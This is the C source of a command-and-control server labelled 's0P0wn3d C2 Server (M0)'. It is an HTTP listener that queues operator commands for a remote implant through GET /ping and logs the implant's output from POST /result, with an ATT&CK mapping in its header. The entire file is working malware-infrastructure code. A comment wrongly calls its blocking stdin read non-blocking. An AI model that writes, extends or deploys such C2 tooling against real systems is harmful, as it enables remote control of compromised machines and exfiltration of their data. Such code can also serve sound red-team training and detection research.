/*
 * controller/main.c — s0P0wn3d C2 Server (M0)
 *
 * HTTP server on port 8080.
 *   GET  /ping   → returns {"cmd": "<next command>"}
 *   POST /result → logs the agent's output
 *
 * For M0, commands are read from stdin (one per line).
 * In later milestones, a proper CLI will replace this.
 *
 * Build: gcc (Linux/Mac) or x86_64-w64-mingw32-gcc (Windows)
 * ATT&CK: T1071.001 (Web Protocols)
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>

#ifdef _WIN32
  #include <winsock2.h>
  #include <ws2tcpip.h>
  #pragma comment(lib, "ws2_32.lib")
#else
  #include <sys/socket.h>
  #include <netinet/in.h>
  #include <arpa/inet.h>
  #include <unistd.h>
  #include <pthread.h>
#endif

#include "../shared/protocol.h"
#include "../shared/http.h"
#include "../shared/cJSON.h"

/* ── Command queue (M0: simple ring buffer) ────────────────────────── */

#define CMD_QUEUE_SIZE 16

static char cmd_queue[CMD_QUEUE_SIZE][MAX_CMD_LEN];
static int  cmd_head = 0;
static int  cmd_tail = 0;
static int  cmd_count = 0;

static void queue_command(const char *cmd)
{
    if (cmd_count >= CMD_QUEUE_SIZE) {
        fprintf(stderr, "[controller] command queue full, dropping\n");
        return;
    }
    strncpy(cmd_queue[cmd_head], cmd, MAX_CMD_LEN - 1);
    cmd_queue[cmd_head][MAX_CMD_LEN - 1] = '\0';
    cmd_head = (cmd_head + 1) % CMD_QUEUE_SIZE;
    cmd_count++;
}

static int dequeue_command(char *out, size_t out_size)
{
    if (cmd_count == 0) return 0;
    strncpy(out, cmd_queue[cmd_tail], out_size - 1);
    out[out_size - 1] = '\0';
    cmd_tail = (cmd_tail + 1) % CMD_QUEUE_SIZE;
    cmd_count--;
    return 1;
}

/* ── Request handler ───────────────────────────────────────────────── */

static void handle_request(int client_fd, const char *client_addr)
{
    char buf[16384];
    int n = recv(client_fd, buf, sizeof(buf) - 1, 0);
    if (n <= 0) return;
    buf[n] = '\0';

    http_request_t req;
    if (http_parse_request(buf, (size_t)n, &req) != 0) {
        char resp[512];
        size_t len = http_build_response(resp, sizeof(resp), 400,
                                         "text/plain", "Bad Request");
        send(client_fd, resp, len, 0);
        return;
    }

    char response_body[8192];
    int status = 200;

    if (strcmp(req.method, "GET") == 0 && strcmp(req.path, EP_PING) == 0) {
        /* Return next command from queue, or empty cmd for heartbeat */
        char cmd[MAX_CMD_LEN] = "";
        dequeue_command(cmd, sizeof(cmd));

        cJSON *root = cJSON_CreateObject();
        cJSON_AddStringToObject(root, "cmd", cmd);
        cJSON_AddStringToObject(root, "session", SESSION_ID);
        char *str = cJSON_PrintUnformatted(root);
        snprintf(response_body, sizeof(response_body), "%s", str);
        free(str);
        cJSON_Delete(root);

        printf("[controller] %s → GET /ping (cmd: \"%s\")\n", client_addr, cmd);

    } else if (strcmp(req.method, "POST") == 0 && strcmp(req.path, EP_RESULT) == 0) {
        /* Log the output */
        cJSON *root = cJSON_Parse(req.body);
        if (root) {
            cJSON *out = cJSON_GetObjectItem(root, "output");
            if (cJSON_IsString(out)) {
                printf("[controller] %s → POST /result:\n", client_addr);
                printf("  %s\n", out->valuestring);
            }
            cJSON_Delete(root);
        }
        snprintf(response_body, sizeof(response_body), "{\"status\":\"ok\"}");

    } else {
        status = 404;
        snprintf(response_body, sizeof(response_body), "{\"error\":\"not found\"}");
    }

    char resp[16384];
    size_t len = http_build_response(resp, sizeof(resp), status,
                                     "application/json", response_body);
    send(client_fd, resp, len, 0);
}

/* ── Thread per connection (POSIX) ─────────────────────────────────── */

#ifndef _WIN32
static void *handle_client(void *arg)
{
    int fd = *(int *)arg;
    free(arg);

    char addr[INET_ADDRSTRLEN] = "?";
    struct sockaddr_in client_addr;
    socklen_t addr_len = sizeof(client_addr);
    if (getpeername(fd, (struct sockaddr *)&client_addr, &addr_len) == 0)
        inet_ntop(AF_INET, &client_addr.sin_addr, addr, sizeof(addr));

    handle_request(fd, addr);
    close(fd);
    return NULL;
}
#endif

/* ── Main ──────────────────────────────────────────────────────────── */

int main(void)
{
#ifdef _WIN32
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);
#endif

    /* Create listening socket */
    int server_fd = socket(AF_INET, SOCK_STREAM, 0);
    if (server_fd < 0) {
        perror("[controller] socket");
        return 1;
    }

    int opt = 1;
    setsockopt(server_fd, SOL_SOCKET, SO_REUSEADDR, (const char *)&opt, sizeof(opt));

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = INADDR_ANY;
    addr.sin_port = htons(C2_PORT);

    if (bind(server_fd, (struct sockaddr *)&addr, sizeof(addr)) != 0) {
        perror("[controller] bind");
        return 1;
    }

    if (listen(server_fd, 5) != 0) {
        perror("[controller] listen");
        return 1;
    }

    printf("[controller] s0P0wn3d C2 server listening on port %d\n", C2_PORT);
    printf("[controller] Type commands (one per line) to queue for the agent.\n");
    printf("[controller] Type 'quit' to exit.\n");

    /*
     * M0: single-threaded accept loop + stdin reading.
     * For a proper implementation, use a thread pool or select/poll.
     * This is sufficient for the heartbeat demo.
     */

    char line[MAX_CMD_LEN];
    int running = 1;

    while (running) {
        /* Set a short timeout on accept so we can read stdin */
#ifdef _WIN32
        DWORD timeout = 1000; /* 1s */
        setsockopt(server_fd, SOL_SOCKET, SO_RCVTIMEO, (const char *)&timeout, sizeof(timeout));
#else
        struct timeval tv = { 1, 0 };
        setsockopt(server_fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
#endif

        /* Try to read a command from stdin (non-blocking check) */
        if (fgets(line, sizeof(line), stdin)) {
            line[strcspn(line, "\r\n")] = '\0';
            if (strcmp(line, "quit") == 0) {
                running = 0;
                break;
            }
            if (line[0] != '\0') {
                queue_command(line);
                printf("[controller] queued: \"%s\"\n", line);
            }
        }

        /* Accept incoming connections */
        struct sockaddr_in client_addr;
        socklen_t client_len = sizeof(client_addr);
        int client_fd = accept(server_fd, (struct sockaddr *)&client_addr, &client_len);

        if (client_fd >= 0) {
            char addr_str[INET_ADDRSTRLEN];
            inet_ntop(AF_INET, &client_addr.sin_addr, addr_str, sizeof(addr_str));

#ifdef _WIN32
            handle_request(client_fd, addr_str);
            closesocket(client_fd);
#else
            /* Spawn a thread for this client */
            int *fd_ptr = malloc(sizeof(int));
            *fd_ptr = client_fd;
            pthread_t thread;
            pthread_create(&thread, NULL, handle_client, fd_ptr);
            pthread_detach(thread);
#endif
        }
    }

#ifdef _WIN32
    closesocket(server_fd);
    WSACleanup();
#else
    close(server_fd);
#endif

    printf("[controller] shutting down.\n");
    return 0;
}